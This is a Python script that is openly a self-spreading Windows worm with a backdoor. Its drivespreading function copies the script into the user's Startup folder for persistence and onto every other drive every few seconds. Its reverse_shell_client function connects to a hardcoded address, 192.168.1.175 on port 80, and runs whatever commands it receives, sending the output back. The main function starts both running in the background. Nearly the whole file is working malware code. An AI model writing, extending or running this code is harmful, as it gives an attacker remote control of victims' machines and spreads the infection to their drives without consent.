import argparse
import nmap
import paramiko
import os
import socket
import subprocess
from urllib.request import urlopen
import urllib
import time
from ftplib import FTP
import ftplib
from shutil import copy2
import win32api
import netifaces
from threading import Thread

# ----- -----
import networking
# ----- -----

import coloredlogs, logging
logger = logging.getLogger(__name__)
coloredlogs.install(fmt='%(message)s', level='DEBUG', logger=logger)

# gets gateway of the network
gws = netifaces.gateways()
gateway = gws['default'][netifaces.AF_INET][0]

# Your existing functions ...

def drivespreading():
    bootfolder = os.path.expanduser('~') + "/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/"
    while True:
        drives = win32api.GetLogicalDriveStrings()
        drives = drives.split('\000')[:-1]
        logger.debug(f"Drives found: {drives}")
        for drive in drives:
            try:
                if "C:\\" == drive:
                    copy2(__file__, bootfolder)
                else:
                    copy2(__file__, drive)
            except Exception as e:
                logger.debug(f"Failed copying to {drive}: {e}")
        time.sleep(3)

def start_drive_spreading():
    thread = Thread(target=drivespreading)
    thread.daemon = True
    thread.start()

def reverse_shell_client(master_ip, master_port):
    try:
        slave = socket.socket()
        slave.connect((master_ip, master_port))
        logger.info(f"Connected to master {master_ip}:{master_port}")

        while True:
            command = slave.recv(1024).decode()
            print(command)

            # This 'if' block is specifically for handling the 'exit' command
            if command == "exit":
                slave.send("Exiting shell.".encode())  # Send confirmation
                break  # This breaks out of the while loop, ending the slave's execution

            # For any command *other* than "exit", the code below executes
            output = "output:\n"
            try:
                output += subprocess.getoutput(command)
            except Exception as e:
                output += f"Error executing command: {e}"

            slave.send(output.encode())

    except Exception as e:
        logger.error(f"Reverse shell connection error: {e}")
    finally:
        slave.close()

def main():


    start_drive_spreading()

    shell_thread = Thread(target=reverse_shell_client, args=("192.168.1.175", 80))
    shell_thread.daemon = True
    shell_thread.start()

    while True:
        time.sleep(10)

if __name__ == "__main__":
    main()
